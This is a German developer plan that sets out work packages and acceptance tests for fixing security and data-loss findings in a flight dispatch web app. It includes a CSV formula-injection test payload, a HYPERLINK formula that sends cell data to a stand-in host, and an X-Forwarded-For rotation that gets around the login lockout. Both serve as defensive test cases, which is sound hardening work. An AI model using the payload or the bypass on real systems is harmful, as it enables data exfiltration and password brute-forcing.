# Plan: Airflow – Behebung der 13 Review-Befunde

Erstellt: 2026-09-04 · Rolle: projektleiter · Basis: `main` @ a54a7fd (v3.7.0-5)

## Ziel
Die drei Datenverlust-/Sicherheitsbefunde (veralteter Flugzeugstand beim W&B-Speichern, stumm verworfene Admin-Aktionen, Verschieben einer fliegenden Gruppe) sind behoben, ohne dass Client- und Server-Reducer auseinanderlaufen. Die Auth-Oberfläche (Passwortwechsel, Benutzernamen, Login-Sperre) ist gehärtet, die CSV-Exporte sind formel-sicher, die Schriften laden ohne Google-Aufruf. Danach existiert erstmals eine automatisierte Testbasis (`node --test`, ohne neue Abhängigkeit) für die reinen ESM-Module `boardLogic.js` und die neuen Helfer, sodass die Reducer-Änderungen dauerhaft abgesichert sind.

## Nicht im Umfang
- **Sperrzeiten über Mitternacht** (Randnotiz zu Befund 13): `hmToMs` legt beide Zeiten konstruktionsbedingt auf den heutigen Tag. Ein Umbau auf echte Zeitstempel berührt `blockRanges`, `nextSlotMs`, die Strip-Anzeige und Altdaten in `board.json` — das ist ein eigenes Vorhaben. Stattdessen wird die Grenze in AP10 sichtbar gemacht (Fehlermeldung + README-Zeile).
- **Aufteilen von `RundflugBoard.jsx`** (2156 Zeilen) bzw. Auslagern des CSS-Template-Strings. Fachlich richtig, aber ein Diff über die gesamte Datei würde mit praktisch jedem Arbeitspaket kollidieren. Vorschlag als Folgevorhaben, nachdem diese 13 Befunde gelandet sind.
- **UI-Testframework** (Vitest/Testing-Library/Playwright). Für den aktuellen Umfang steht der Aufwand (neue devDependencies, jsdom, Build-Kette auf einem Webhosting-Deployment) nicht im Verhältnis. UI-Kriterien werden als exakt beschriebene Handtests formuliert.
- **CSP-Aktivierung und Verschlüsselung „at rest"** (offene README-Punkte). AP8 schafft nur die Voraussetzung für `font-src 'self'`.
- **Versionsstände harmonisieren** und Branch `php-webhosting` — bleibt unangetastet (siehe Randnotizen).
- **Sequenznummern / Versionsstempel im Sync-Protokoll.** Die eigentliche Ursache hinter Befund 1 und 2 ist das Modell „optimistisch anwenden, letzte Aktion gewinnt, kein Konfliktnachweis". Der hier geplante Fix (Server lehnt ab und schickt den autoritativen Stand nach) entschärft das, beseitigt es aber nicht. Auf die Roadmap, nicht in dieses Paket.
- **Eigenes Passwort des Admins bei Fremd-Reset** abfragen (Nice-to-have, nicht Teil von Befund 4).

## Annahmen
- **A1 — `node --test` ist verfügbar.** README fordert Node 18+, konsoleH läuft auf Node 24, lokal liegt v26.3.0. `node --test` ist ab 18 vorhanden, `boardLogic.js` importiert nichts außer sich selbst. Begründung: einzige Möglichkeit für automatisierte Kriterien ohne neue Abhängigkeit.
- **A2 — `data/board.json` und `data/users.json` existieren nur auf Produktivsystemen**, im Repo liegt nur `data/.gitkeep`. Migrations- und Kompatibilitätskriterien werden deshalb gegen selbst gebaute Fixture-Dateien geprüft, nicht gegen Repo-Inhalte.
- **A3 — Rollen-Accounts werden geteilt.** Bei einem Flugplatzfest sitzt „dispatch" wahrscheinlich auf mehreren Tablets mit demselben Login. Deshalb wird beim Selbst-Passwortwechsel **nicht** global ausgeloggt (das würde mitten im Betrieb alle Tablets rauswerfen); bei einem Admin-Reset für ein fremdes Konto dagegen schon (dort ist Aussperren gerade der Zweck).
- **A4 — Die App wird unter der Domain-Wurzel ausgeliefert** (`airflow.akaflieg-freiburg.de`, Arbeitsverzeichnis `public_html/airflow`, SPA-Fallback auf `/`). Relevant für die Font-URLs in AP8; abgesichert wird trotzdem über Vite-Asset-Importe statt handgeschriebener Pfade.
- **A5 — Benutzername: 3–32 Zeichen nach `trim()`.** Es gibt keine dokumentierte Regel; die Grenzen sind gesetzt, damit `""` und Unfälle wie 500-Zeichen-Namen ausgeschlossen sind, ohne bestehende Namen (`max.mueller`, `admin`) zu brechen.
- **A6 — Rein numerische CSV-Zellen werden nicht mit `'` präfixiert** (`-5`, `12,3`), damit die Ø-Spalten der Detailstatistik in Excel Zahlen bleiben. Alles andere mit führendem `= + - @ TAB CR` wird neutralisiert.
- **A7 — Ein „Release" heißt: `git pull` + `npm run build` + konsoleH-Neustart + Strg+F5 auf allen Geräten.** Änderungen an `boardLogic.js`/`server.js` sind ohne Neustart wirkungslos (README-Update-Routine).

## Arbeitspakete

**Reihenfolge und Parallelität**

| Spur | Pakete | Regel |
|---|---|---|
| Spur 1 (Board-Kern) | AP0 → AP1 → AP2 → AP10 | strikt seriell, alle vier fassen `boardLogic.js` bzw. `DetailModal` an |
| Spur 2 (Server-Auth) | AP5 → AP6 → AP7 | seriell empfohlen (alle in `server/server.js`, benachbarte Regionen); ein Entwickler |
| Spur 3 (Sync-Protokoll) | AP3 | parallel zu Spur 1 und 2 möglich (WS-Handler + WS-Effekt, keine Überschneidung) |
| Spur 4 (UI/Export) | AP4, AP8, AP9 | untereinander parallel |

Einzige spurübergreifende Kollision: **AP4 und AP1 fassen beide `WBEditor` an.** AP1 zuerst mergen, AP4 danach rebasen.

**Release-Empfehlung (Push-back):** Nicht alle 13 Befunde in einem Release ausrollen. Das ist ein W&B-Werkzeug für echte Flüge. Vorschlag zwei Releases: **Release A = AP0–AP4** (die drei „hoch"-Befunde plus Gating/Protokoll), vollständig durchgetestet und mindestens einen Tag vor einer Veranstaltung ausgerollt. **Release B = AP5–AP10.** Vor jedem Release `data/board.json` und `data/users.json` sichern.

---

### AP0 — Testbasis für die reinen Module (`node --test`)
- **Aufgabe:** `"test": "node --test test/"` in `package.json` ergänzen (keine neue Abhängigkeit). Verzeichnis `test/` anlegen mit `boardLogic.test.js` und einem Fixture-Helfer, der eine deterministische Flotte baut (feste `id`s, feste `ts`, kein `Math.random`/`Date.now` in Assertions). Alle heute existierenden Reducer-Fälle mit je mindestens einem Positiv- und, wo sinnvoll, einem Negativfall abdecken. Kurzer Abschnitt „Tests" im README unter *Entwicklung*.
- **Betroffene Dateien:** `package.json`, neu `test/boardLogic.test.js`, `test/fixtures.js`, `README.md`
- **Akzeptanzkriterien:**
  - [ ] `npm test` läuft durch und beendet mit Exit-Code 0; Laufzeit < 5 s.
  - [ ] `git diff package.json` zeigt **keine** neue Zeile unter `dependencies` oder `devDependencies`, nur das `test`-Script.
  - [ ] Abgedeckt sind mindestens: `startNow`, `addBacklog`, `pullToBriefing` (mit und ohne `groupId`), `takeoff`, `land` (inkl. `flightLog`-Eintrag, `flights`/`guestsFlown`/`childrenFlown`), `cancelActive` (mit `back:true` und `false`), `removeBacklog`, `toggleAus`, `addBlock`, `removeBlock`, `saveAircraft`, `createAircraft`, `removeAircraft`, `endOfDay`, `importFleet`, `addPassenger`, `removePassenger`, `moveGroup` (active→backlog, backlog→active, backlog→backlog) sowie ein unbekannter Aktionstyp (Flotte unverändert).
  - [ ] Reinheitstest: für jeden Aktionstyp gilt, dass die Eingangsflotte nach dem Aufruf tief-gleich zu einem vorher gezogenen `structuredClone` ist (keine Mutation).
  - [ ] `applyConfig` mit `setConfig` und mit unbekanntem Typ getestet.
  - [ ] README nennt `npm test` und den Hinweis, dass nur `boardLogic.js` und die reinen Helfer automatisiert geprüft werden — UI und Server sind Handtest.

### AP1 — W&B-Editor schreibt keinen Betriebszustand mehr zurück (Befund 1)
- **Aufgabe:** `norm()` in `WBEditor` liefert nur noch die tatsächlich editierbaren Felder plus `id`: `{ id, reg, type, pilotName, pilotPhone, cycleMin, example:false, wb }`. Zusätzlich — und das ist der eigentliche Schutz — nimmt der Reducer im Fall `saveAircraft` **serverseitig eine Whitelist** und merged statt zu ersetzen: aus `a.ac` werden ausschließlich diese Schlüssel übernommen, alles andere am bestehenden Objekt bleibt stehen. Damit ist auch ein alter Browser-Tab harmlos, der während eines rollenden Deployments noch das komplette Objekt schickt. `createAircraft` bleibt unverändert (volles Objekt), wird aber in `FleetModal.create()` um die fehlenden Felder `flights: 0, guestsFlown: 0, childrenFlown: 0, flightLog: []` ergänzt, damit neue Flieger in den Statistik-Exporten sauber auftauchen.
- **Abhängigkeit:** AP0.
- **Betroffene Dateien:** `src/boardLogic.js` (Fall `saveAircraft`, Z. 92–93), `src/RundflugBoard.jsx` (`norm()` Z. 1818–1822, `create()` Z. 1689–1693), `test/boardLogic.test.js`
- **Akzeptanzkriterien:**
  - [ ] Unit-Test bildet das Review-Szenario nach: Flotte mit `status:"frei"`, Backlog `[Mueller]`, `flights:6`, `guestsFlown:13`, `childrenFlown:2`, `flightLog.length:2`; darauf `saveAircraft` mit einem **veralteten Vollobjekt** (`flights:5`, Backlog `[Mueller]` ohne Schmidt, `flightLog.length:1`, geänderter `type`). Ergebnis: `flights===6`, `guestsFlown===13`, `flightLog.length===2`, Backlog unverändert, `type` übernommen.
  - [ ] Unit-Test: `saveAircraft` mit `status:"luft"` und gesetztem `active` am Bestandsobjekt lässt `status`, `active`, `cycleStartTs` unverändert, auch wenn die Payload `status:"frei"`/`active:null` enthält.
  - [ ] Unit-Test: `saveAircraft` mit einer `id`, die nicht in der Flotte ist, ändert nichts.
  - [ ] Unit-Test: `saveAircraft` mit einer Payload **ohne** `wb` lässt das bestehende `wb` intakt (kein Verlust der W&B-Werte durch eine Teil-Payload).
  - [ ] Test der Payload-Form: `norm()` (ausgelagert oder über die Whitelist-Konstante geprüft) enthält keinen der Schlüssel `status`, `active`, `backlog`, `blocks`, `cycleStartTs`, `flights`, `guestsFlown`, `childrenFlown`, `flightLog`.
  - [ ] Handtest zu zweit, protokolliert: Browser A (admin) öffnet den W&B-Editor von D-KEWW. Browser B bucht in der Zwischenzeit eine Gruppe in den Backlog, holt eine andere ins Briefing, startet und landet sie. Browser A ändert nur den Typ-Text und speichert. Danach in **beiden** Browsern: `status`, Backlog-Inhalt, `flights`, `guestsFlown` und die Zeilenzahl der Detailstatistik-CSV sind identisch zum Stand direkt vor dem Speichern; nur der Typ-Text ist neu.
  - [ ] Handtest Altdaten: eine `data/board.json` aus dem Stand *vor* der Änderung (Kopie ziehen) startet fehlerfrei; ein anschließendes W&B-Speichern verliert keine Felder (`jq 'keys'` des betroffenen Fliegers vor/nach vergleichen).
  - [ ] `npm test` grün.

### AP2 — Gruppe im Flug ist nicht verschiebbar (Befund 3)
- **Aufgabe:** Drei Ebenen. (a) In `GroupRow` den „Verschieben"-Button für die aktive Gruppe nur rendern, wenn `ac.status !== "luft"` (Briefing bleibt verschiebbar — dort hat kein Flug stattgefunden, das ist gewolltes Verhalten). (b) `MoveGroupModal.submit()` bricht ab, wenn `fromWhere === "active" && fromAc.status === "luft"`. (c) Im Reducer `moveGroup` denselben Fall als No-op behandeln: Quelle in der Luft und `fromWhere === "active"` → Flotte unverändert zurückgeben. Der Reducer darf **keine** Landung erfinden (kein `flightLog`, keine Zähler) — er darf die Aktion nur verweigern, damit Client und Server identisch rechnen.
- **Abhängigkeit:** AP0; nach AP1 mergen (beide in `boardLogic.js`).
- **Betroffene Dateien:** `src/boardLogic.js` (Fall `moveGroup`, Z. 121–140), `src/RundflugBoard.jsx` (`GroupRow` Z. 1445–1451, `MoveGroupModal.submit` Z. 1267–1284), `test/boardLogic.test.js`
- **Akzeptanzkriterien:**
  - [ ] Unit-Test: `moveGroup` mit `fromWhere:"active"` von einem Flieger mit `status:"luft"` → Rückgabe ist tief-gleich zur Eingangsflotte (auch das Zielflugzeug unverändert).
  - [ ] Unit-Test: `moveGroup` mit `fromWhere:"active"` von einem Flieger mit `status:"briefing"` funktioniert weiterhin: Quelle wird `frei`/`active:null`/`cycleStartTs:null`, Ziel bekommt die Gruppe.
  - [ ] Unit-Test: `moveGroup` aus dem Backlog eines fliegenden Fliegers funktioniert weiterhin (der Flug ist davon nicht betroffen).
  - [ ] Handtest: Flieger in der Luft, Detail-Modal öffnen → beim aktiven Flug erscheint **kein** „Verschieben"-Button; beim Backlog-Eintrag desselben Fliegers schon.
  - [ ] Handtest: Flieger im Briefing → „Verschieben" ist vorhanden und funktioniert wie bisher.
  - [ ] Regressionstest Statistik: kompletter Zyklus (Buchung → Briefing → Start → Landung) erhöht `flights` um 1 und erzeugt genau eine neue Zeile in der Detailstatistik-CSV.
  - [ ] `npm test` grün.

### AP3 — Server meldet Ablehnungen, Client resynchronisiert; ein WS-Connect nach Login (Befunde 2b, 8)
- **Aufgabe:** Server: die beiden nackten `return` in `server/server.js` (Z. 386 `mustChangePassword`, Z. 387 `!mayPerform`) ersetzen durch: `{type:"actionRejected", action:m.type, reason:"forbidden"|"mustChangePassword"}` **nur an den betroffenen Socket**, direkt gefolgt von einem `{type:"state", fleet, config}` an denselben Socket (autoritativer Resync). Kein Broadcast, keine Zustandsänderung, zusätzlich ein Audit-Eintrag `action_denied`. Client: `actionRejected` in `ws.onmessage` behandeln und einen sichtbaren, selbst verschwindenden Hinweis anzeigen („Aktion nicht erlaubt — Stand wurde vom Server neu geladen"); die unmittelbar folgende `state`-Nachricht setzt den Stand über den bestehenden Pfad zurück. Login-Zweischritt entfernen: `onLogin` setzt `authStatus` genau einmal (kein `setTimeout(…, 50)`), und `ws.onclose` steigt bei `stop === true` vor `setConnected(false)` aus.
- **Abhängigkeit:** keine; parallel zu allen anderen Spuren.
- **Betroffene Dateien:** `server/server.js` (Z. 358–393), `src/RundflugBoard.jsx` (WS-Effekt Z. 548–584, `LoginPage`-Callback Z. 643–648, Hinweis-Banner)
- **Akzeptanzkriterien:**
  - [ ] Handtest zu zweit, mit Zahlen protokolliert: Nutzer mit Rolle `dispatch` ändert im W&B-Editor MTOW von 770 auf 800 und speichert. Erwartung: innerhalb von ≤ 1 s steht wieder **770** im Board, ein Hinweis ist sichtbar. Browser B (admin) sieht zu keinem Zeitpunkt 800. `data/board.json` enthält weiterhin 770.
  - [ ] Rolle `viewer` sendet über die DevTools-Konsole eine `takeoff`-Aktion auf dem offenen WebSocket → `actionRejected` kommt zurück, kein anderer Client bekommt einen Broadcast, `data/board.json` ändert sich nicht (mtime vergleichen).
  - [ ] `data/audit.log` enthält für jeden abgelehnten Versuch genau eine Zeile mit `event:"action_denied"`, Benutzername, Rolle und Aktionstyp.
  - [ ] Nutzer mit `mustChangePassword` sendet eine Aktion → gleicher Ablehnungspfad mit `reason:"mustChangePassword"`.
  - [ ] Nach dem Login zeigt der DevTools-Tab „Network → WS" **genau eine** WebSocket-Verbindung; die Verbindungsanzeige steht dauerhaft auf „verbunden" (5 Minuten beobachten). `grep -n "setTimeout(() => setAuthStatus" src/RundflugBoard.jsx` liefert keinen Treffer mehr.
  - [ ] Reconnect-Regression: Server stoppen → Anzeige wechselt auf „offline"; Server starten → innerhalb von ≤ 3 s wieder „verbunden", Stand ist aktuell.
  - [ ] Der Hinweis blockiert die Bedienung nicht (kein modaler Dialog) und verschwindet von selbst.

### AP4 — Admin-Aktionen in der Flottenverwaltung sauber gaten (Befund 2a)
- **Aufgabe:** In `FleetModal` bekommen „Flieger anlegen" (Z. 1762), der Löschen-Button je Flottenzeile (Z. 1754 → `remove`, Z. 1694) und „Flotte importieren" (Z. 1733, inkl. verstecktem File-Input) dieselbe `isAdmin`-Bedingung wie „Tagesabschluss"/„Zurücksetzen". Der W&B-Editor bleibt für `dispatch` **lesbar**, aber schreibgeschützt: `WBEditor` erhält eine Prop `readOnly`; alle Eingaben `disabled`, „Speichern" entfällt, ein Hinweis „Nur Admins können W&B-Werte ändern" steht im Fuß. Begründung: `FleetModal` enthält auch Titel/Untertitel (`setConfig` ist laut `ACTION_RIGHTS` für `dispatch` erlaubt) und die Exporte — das Modal darf also nicht komplett gesperrt werden, und Dispatch soll die W&B-Werte weiterhin nachschlagen können. In der PR-Beschreibung eine Tabelle „Button → ausgelöste Aktion → `ACTION_RIGHTS`-Eintrag → UI-Bedingung" ablegen.
- **Abhängigkeit:** nach AP1 mergen (beide in `WBEditor`). Sonst frei parallel.
- **Betroffene Dateien:** `src/RundflugBoard.jsx` (`FleetModal` Z. 1608–1808, `WBEditor` Z. 1810–1883)
- **Akzeptanzkriterien:**
  - [ ] Als `dispatch`: Zahnrad öffnet das Modal; „Flieger anlegen", die Papierkorb-Symbole in der Flottenliste und „Flotte importieren" sind **nicht im DOM** (nicht nur ausgegraut).
  - [ ] Als `dispatch`: Klick auf eine Flottenzeile öffnet den W&B-Editor; jedes `input`/`button` im Formularbereich hat `disabled`; es existiert kein „Speichern"-Button; „Abbrechen" schließt.
  - [ ] Als `dispatch`: „Texte speichern", die autoPrint-Checkbox, „Flotte exportieren", „Statistik (CSV)" und „Detailstatistik (CSV)" funktionieren unverändert.
  - [ ] Als `admin`: alle Buttons vorhanden, alle Funktionen unverändert (Anlegen, Löschen, Import, Speichern, Tagesabschluss, Zurücksetzen).
  - [ ] Als `kasse`, `groundcrew`, `viewer`: das Zahnrad ist weiterhin nicht sichtbar.
  - [ ] Abgleich-Tabelle liegt vor und deckt sich mit `ACTION_RIGHTS`: für `saveAircraft`, `createAircraft`, `removeAircraft`, `importFleet`, `reset`, `endOfDay` ist der Rechte-Eintrag `[]` **und** die UI-Bedingung `isAdmin`.
  - [ ] Gegenprobe mit AP3: falls AP3 bereits gemergt ist, löst kein UI-Pfad mehr eine `actionRejected`-Nachricht aus, wenn man als `dispatch` alle sichtbaren Buttons durchklickt.

### AP5 — Passwortwechsel verlangt das alte Passwort (Befunde 4, 11)
- **Aufgabe:** `PUT /api/users/:id/password` sauber in drei Fälle trennen: (1) Selbstwechsel ohne `mustChangePassword` → `currentPassword` Pflicht, `verifyPwd` gegen den gespeicherten Hash, bei Fehlschlag 403. (2) Erzwungener Erstwechsel (`mustChangePassword`) → ebenfalls `currentPassword` Pflicht; der Nutzer kennt es systembedingt (`admin/admin` bzw. das vom Admin vergebene). (3) Admin ändert ein **fremdes** Konto → kein `currentPassword`; zusätzlich werden hier alle Sessions des Zielnutzers verworfen (Aussperren ist der Zweck des Resets). Beim Selbstwechsel bleiben andere Sessions bewusst bestehen (Annahme A3). Client: `ChangePasswordModal` bekommt ein Feld „Aktuelles Passwort" (im Admin-für-fremd-Fall ausgeblendet), der Placeholder wird von „mind. 4 Zeichen" auf „mind. 8 Zeichen" korrigiert.
- **Abhängigkeit:** keine; erste Aufgabe in Spur 2.
- **Betroffene Dateien:** `server/server.js` (Z. 306–323), `src/RundflugBoard.jsx` (`ChangePasswordModal` Z. 456–500, Aufrufstellen Z. 653 und 776–778)
- **Akzeptanzkriterien:**
  - [ ] curl-Protokoll, jeweils mit Statuscode: Selbstwechsel ohne `currentPassword` → **400**; mit falschem `currentPassword` → **403**; mit richtigem und `newPassword` ≥ 8 → **200**; mit richtigem, aber `newPassword` 7 Zeichen → **400**.
  - [ ] Admin ändert ein fremdes Konto ohne `currentPassword` → **200**; das Zielkonto hat danach `mustChangePassword: true` in `data/users.json`.
  - [ ] Sessions: Zielnutzer meldet sich in zwei Browsern an (zwei Token). Admin setzt dessen Passwort zurück → **beide** Token liefern bei der nächsten Anfrage 401 bzw. der WebSocket bekommt `authError`.
  - [ ] Sessions bei Selbstwechsel: derselbe Nutzer in zwei Browsern, ändert in Browser A sein Passwort → Browser B bleibt angemeldet und arbeitsfähig (Annahme A3, bewusste Entscheidung).
  - [ ] Erzwungener Erstwechsel: frischer `admin/admin`-Zustand → Board ist gesperrt, Modal verlangt aktuelles Passwort `admin`, nach erfolgreichem Wechsel ist das Board nutzbar.
  - [ ] Ein abgegriffenes Token allein reicht nicht mehr: mit gültigem Bearer-Token, aber ohne Kenntnis des alten Passworts ist kein Passwortwechsel möglich (403).
  - [ ] Der Placeholder im Feld „Neues Passwort" lautet „mind. 8 Zeichen"; `grep -n "mind. 4 Zeichen" src/RundflugBoard.jsx` liefert keinen Treffer.
  - [ ] `data/audit.log` enthält weiterhin `user_password` mit `by`, `target` und `self`.

### AP6 — Benutzernamen normalisieren, Altbestand migrieren (Befund 5)
- **Aufgabe:** In `POST /api/users` zuerst `const name = String(username ?? "").trim()` bilden und **danach** prüfen: nicht leer, Länge 3–32 (Annahme A5), `findByName(name)` frei. Gespeichert wird `name`. Zusätzlich beim Serverstart eine Migration über `data/users.json`: Namen trimmen; Einträge, deren Name danach leer ist, in `_ungueltig_<id-präfix>` umbenennen; case-insensitiv doppelte Namen — der erste Treffer (der einzige, der sich anmelden kann) behält den Namen, jeder weitere wird zu `<name>~2`, `<name>~3`. **Nichts wird gelöscht.** Vor dem ersten Umschreiben einmalig `data/users.json.bak` anlegen; jede Änderung als Konsolen-Warnung und als Audit-Eintrag `user_migrate` protokollieren.
- **Abhängigkeit:** nach AP5 (angrenzende Region in `server/server.js`).
- **Betroffene Dateien:** `server/server.js` (`loadUsers`/Startblock Z. 51–80, `POST /api/users` Z. 260–277)
- **Akzeptanzkriterien:**
  - [ ] Bei existierendem `admin`: `POST /api/users` mit `" admin "` → **400** „Benutzername bereits vergeben"; mit `"Admin"` → **400**; mit `"   "` → **400**; mit `"ab"` → **400**; mit `" max.mueller "` → **201**, und in `data/users.json` steht `"max.mueller"` ohne Leerzeichen.
  - [ ] Migration gegen eine präparierte `data/users.json` mit vier Einträgen (`admin`, `admin` (Duplikat), `" kasse "`, `""`): Server startet ohne Fehler; `data/users.json.bak` ist **byteidentisch** zur Ausgangsdatei; danach enthält die Datei `admin`, `admin~2`, `kasse`, `_ungueltig_<id>`; kein Eintrag ist verschwunden (Anzahl bleibt 4).
  - [ ] Der erste `admin` kann sich weiterhin mit seinem bisherigen Passwort anmelden.
  - [ ] Idempotenz: zweiter Serverstart schreibt keine weitere `.bak`-Datei, ändert `users.json` nicht (mtime unverändert) und gibt keine Migrationswarnung aus.
  - [ ] Migrationsschritte stehen in `data/audit.log` als `user_migrate` mit altem und neuem Namen.
  - [ ] README/Betriebsnotiz: Hinweis, dass umbenannte Konten (`~2`, `_ungueltig_*`) manuell nachbereitet oder gelöscht werden müssen.

### AP7 — Login-Sperre nicht mehr per `X-Forwarded-For` umgehbar (Befund 10)
- **Aufgabe:** `app.set("trust proxy", 1)` an eine Umgebungsvariable hängen: `TRUST_PROXY=1`/`true` → wie bisher; unset oder alles andere → Trust-Proxy aus, `req.ip` kommt aus der TCP-Verbindung. Default **aus** (fail-closed für den dokumentierten lokalen Betrieb). Beim Start eine Zeile loggen, welcher Modus aktiv ist und was das für Rate-Limit und HSTS bedeutet. Die Rate-Limit-Logik (`loginBlockedSec`, `noteLoginFail` plus eine neue `pruneLoginFails(now)`) nach `server/loginLimiter.js` als reines, nebenwirkungsfreies ESM-Modul auslagern, damit sie mit `node --test` prüfbar wird (`server.js` selbst startet beim Import einen Listener und ist nicht unit-testbar). `pruneLoginFails` in den bestehenden Stunden-Interval einhängen, der bisher nur `sessions` aufräumt. README: neuer Abschnitt „Umgebungsvariablen", `TRUST_PROXY=1` in der konsoleH-Tabelle, plus Warnung zur HSTS-Kopplung.
- **Abhängigkeit:** nach AP6 (Spur 2). Der Test kommt in die von AP0 angelegte Struktur — AP0 sollte gemergt sein.
- **Betroffene Dateien:** `server/server.js` (Z. 178, 192–206, Cleanup Z. 102–105, Startlog Z. 396–400), neu `server/loginLimiter.js`, neu `test/loginLimiter.test.js`, `README.md`
- **Akzeptanzkriterien:**
  - [ ] Ohne `TRUST_PROXY`, Server auf Port 3000: 9 Login-Versuche mit falschem Passwort und **jedes Mal einem anderen** `X-Forwarded-For` → der 9. Versuch antwortet **429**. (Vor dem Fix: neunmal 401.)
  - [ ] Mit `TRUST_PROXY=1`: dieselbe Schleife zählt pro `X-Forwarded-For` getrennt (kein 429 nach 9 verschiedenen Werten) — das Proxy-Verhalten ist erhalten.
  - [ ] Mit `TRUST_PROXY=1` und `-H "X-Forwarded-Proto: https"` liefert `curl -I` den `Strict-Transport-Security`-Header; ohne `TRUST_PROXY` und ohne echtes HTTPS nicht.
  - [ ] Startlog nennt in beiden Modi genau eine unmissverständliche Zeile, z. B. `trust proxy: aus (X-Forwarded-For wird ignoriert)`.
  - [ ] `test/loginLimiter.test.js` deckt ab: unter Limit kein Block; ab `LOGIN_MAX` Sperre für `LOGIN_LOCK`; Fenster läuft ab und setzt zurück; erfolgreicher Login löscht den Eintrag; `pruneLoginFails` entfernt abgelaufene Einträge und lässt aktive Sperren stehen. `npm test` grün.
  - [ ] Speicherleck geschlossen: nach `pruneLoginFails(now + LOGIN_WINDOW + 1)` ist die Map leer (Unit-Test).
  - [ ] README enthält `TRUST_PROXY` in der konsoleH-Tabelle **und** einen expliziten Satz: ohne diese Variable in Produktion ändert sich der Rate-Limit-Schlüssel auf die Proxy-IP und HSTS entfällt.
  - [ ] Deployment-Checkliste im README: nach dem Ausrollen `curl -I https://airflow.akaflieg-freiburg.de` prüfen, dass HSTS gesetzt ist.

### AP8 — Schriften lokal ausliefern statt Google Fonts (Befund 6)
- **Empfehlung und Begründung (Entscheidung im Plan getroffen):** **Nicht** das `@import` nach oben ziehen, sondern die Schriften lokal ausliefern. Der Einzeiler wäre billiger, würde aber genau das erst herstellen, was die Anwendung heute nur versehentlich vermeidet: die Übertragung der IP jedes Nutzers an Google bei jedem Seitenaufruf. Das README behandelt DSGVO ausdrücklich (Gästedaten, Tagesabschluss), die Anwendung ist ein Vereinswerkzeug mit personenbezogenen Daten, und Google Fonts per `@import` ist rechtlich das bekannteste Negativbeispiel überhaupt. Zweitens nennt das README CSP als offenen Punkt — mit lokalen Schriften wird daraus ein simples `font-src 'self'` statt einer Ausnahmeliste für zwei Google-Domains. Drittens hängt der Stand an einem Flugplatz an möglicherweise schlechter Konnektivität; eine Abhängigkeit von einem externen CDN für die Lesbarkeit des Boards ist dort das falsche Risiko.
- **Aufgabe:** `@import`-Zeile (Z. 1945) ersatzlos entfernen. Oswald (500/600/700), Inter (400/500/600/700) und JetBrains Mono (500/700) als **woff2, Latin-Subset** ins Repo legen, per Vite-Asset-Import (`import oswald700 from "./fonts/oswald-700.woff2?url"`) referenzieren und daraus `@font-face`-Regeln am **Anfang** des CSS-Strings erzeugen — so löst Vite die Pfade und das `base:"./"` korrekt auf, unabhängig vom Deployment-Pfad. `font-display: swap` setzen. Alle `font-family`-Deklarationen im CSS-String um Fallback-Stacks ergänzen. Lizenzdateien (SIL OFL) mit ablegen. Variante, falls die Repo-Größe stört: Inter durch `system-ui`-Stack ersetzen und nur Oswald + JetBrains Mono ausliefern — betrifft dann nur die Fließtextschrift.
- **Abhängigkeit:** keine.
- **Betroffene Dateien:** `src/RundflugBoard.jsx` (CSS-String Z. 1909–2156, insbesondere Z. 1945 und alle `font-family`-Zeilen), neu `src/fonts/*.woff2` + `OFL.txt`, `README.md`
- **Akzeptanzkriterien:**
  - [ ] Nach `npm run build` + `npm start`, Hard-Reload mit geöffnetem Network-Tab und Filter `google`: **null** Requests an `fonts.googleapis.com` oder `fonts.gstatic.com` — geprüft auf Login-Seite, Board (hell und dunkel), Buchungs-Ansicht, Detail-Modal, Flotten-Modal und in der Druckvorschau des Beladeplans.
  - [ ] `grep -n "@import" src/RundflugBoard.jsx` liefert keinen Treffer.
  - [ ] In der Browser-Konsole nach `await document.fonts.ready`: `document.fonts.check("700 21px Oswald")`, `document.fonts.check("700 17px 'JetBrains Mono'")` und `document.fonts.check("400 15px Inter")` liefern jeweils `true` (bzw. Inter entfällt, falls die System-Stack-Variante gewählt wird — dann ist die Entscheidung im Commit begründet).
  - [ ] Keine `font-family`-Deklaration ohne Fallback: `grep -nE "font-family:'[^']+';" src/RundflugBoard.jsx` liefert keinen Treffer.
  - [ ] Die App läuft aus `dist/` über den Node-Server (nicht nur über `npm run dev`); die Font-Dateien werden mit 200 und `content-type: font/woff2` ausgeliefert.
  - [ ] Gesamtgröße der neu eingecheckten Font-Dateien ist im Commit genannt und liegt unter 400 KB.
  - [ ] Lizenztext (OFL) liegt neben den Dateien im Repo.
  - [ ] README: unter „Sicherheit → Offen" steht, dass Schriften lokal ausgeliefert werden und CSP damit ohne Google-Ausnahmen möglich wird.

### AP9 — CSV-Export gegen Formel-Injection härten (Befund 9)
- **Aufgabe:** Neues reines Modul `src/csv.js` mit `csvCell(value)` und `toCsv(rows)`. `csvCell` behält das bisherige Verhalten (Quoting bei `"`, `;`, Zeilenumbruch, Verdopplung von `"`) und ergänzt: beginnt der Wert mit `=`, `+`, `-`, `@`, TAB oder CR **und** ist er keine reine Zahl (Annahme A6: `/^-?\d+(?:[.,]\d+)?$/`), wird ein `'` vorangestellt und die Zelle gequotet. Beide lokalen `esc`-Duplikate in `exportStats` (Z. 1619) und `exportDetailStats` (Z. 1628) ersetzen. BOM, `;`-Trenner und CRLF bleiben unverändert (Excel-DE).
- **Abhängigkeit:** AP0 (für das Testverzeichnis). Sonst parallel.
- **Betroffene Dateien:** neu `src/csv.js`, neu `test/csv.test.js`, `src/RundflugBoard.jsx` (Z. 1617–1659)
- **Akzeptanzkriterien:**
  - [ ] `src/csv.js` importiert nichts aus React und lässt sich direkt mit `node` importieren.
  - [ ] Unit-Tests: `=HYPERLINK("http://x.example/"&A1&B1,"Klicken")` → Ergebnis beginnt mit `"'=` und der gesamte Wert ist gequotet; ebenso für `+1`, `@sum`, `\t=1`, `\r=1`; `-Müller` wird präfixiert, `-5` und `12,3` bleiben unverändert; `Meier;Sohn` wird gequotet; `Sagt "Hallo"` wird zu `"Sagt ""Hallo"""`; `null`/`undefined` → leerer String; harmloser Text bleibt unverändert.
  - [ ] Regressionstest `toCsv`: Zeilen mit `\r\n` verbunden, Zellen mit `;`.
  - [ ] `grep -n "const esc = (v)" src/RundflugBoard.jsx` liefert keinen Treffer mehr (beide Duplikate ersetzt).
  - [ ] Handtest: Gast mit Namen `=HYPERLINK("http://x.example/"&A1&B1,"Klicken")` und Ticket `+49` buchen, Flug durchführen, beide CSVs exportieren, in LibreOffice Calc öffnen → beide Zellen zeigen den Text wörtlich, keine Formel, keine Rückfrage nach externen Inhalten.
